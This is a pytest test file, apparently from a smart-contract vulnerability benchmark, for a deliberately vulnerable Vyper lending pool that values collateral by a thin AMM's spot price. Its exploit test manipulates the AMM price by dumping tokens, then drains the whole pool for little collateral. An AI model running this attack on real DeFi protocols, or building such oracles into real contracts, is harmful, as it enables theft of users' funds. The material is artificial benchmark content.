"""
Heldout puppet/PuppetPool (.vy): định giá thế chấp bằng giá spot của pool AMM mỏng.
Bối cảnh: MiniAMM DVT/WETH 10/10 (giá 1 ETH/DVT); PuppetPool giữ 100.000 DVT; attacker có 1.000 DVT và 25 ETH.
Kịch bản: attacker bán 1.000 DVT vào AMM → giá DVT sụp → vay toàn bộ 100.000 DVT với < 25 ETH thế chấp.
"""
import boa
import pytest

from core.deploy import deploy
from core.env import DeFiEnv
from tests.conftest import DATASET, E18, MAX_UINT, load_heldout

GROUP, EXT = "puppet", ".vy"
POOL_DVT = 100_000 * E18


@pytest.fixture
def setup(weth, deployer):
    dvt = DeFiEnv.deploy_token("Damn Valuable Token", "DVT")
    pair = deploy(DATASET.common_path("MiniAMM"), dvt.address, weth.address)
    dvt.mint(deployer, 10 * E18)
    weth.mint(deployer, 10 * E18)
    dvt.approve(pair.address, MAX_UINT)
    weth.approve(pair.address, MAX_UINT)
    pair.addLiquidity(10 * E18, 10 * E18)
    pool = load_heldout(GROUP, "Vuln_PuppetPool" + EXT, dvt.address, weth.address, pair.address)
    dvt.mint(pool.address, POOL_DVT)
    return pool, pair, dvt


def test_normal_usage(setup, alice):
    """Giá 1:1 → vay 1 DVT cần 2 ETH; gửi 3 ETH thì được hoàn 1 ETH; gửi thiếu thì revert."""
    pool, _, dvt = setup
    assert pool.calculateDepositRequired(E18) == 2 * E18
    boa.env.set_balance(alice, 3 * E18)
    with boa.env.prank(alice):
        with boa.reverts("not enough collateral"):
            pool.borrow(E18, alice, value=E18)
        pool.borrow(E18, alice, value=3 * E18)
    assert dvt.balanceOf(alice) == E18 and boa.env.get_balance(alice) == E18 and pool.deposits(alice) == 2 * E18


def test_exploit_vuln(setup, weth, attacker):
    pool, pair, dvt = setup
    dvt.mint(attacker, 1_000 * E18)
    boa.env.set_balance(attacker, 25 * E18)
    with boa.env.prank(attacker):
        dvt.approve(pair.address, MAX_UINT)
        pair.swap(dvt.address, 1_000 * E18, 0)
        need = pool.calculateDepositRequired(POOL_DVT)
        assert need < 25 * E18
        pool.borrow(POOL_DVT, attacker, value=need)
    assert dvt.balanceOf(pool.address) == 0 and dvt.balanceOf(attacker) == POOL_DVT
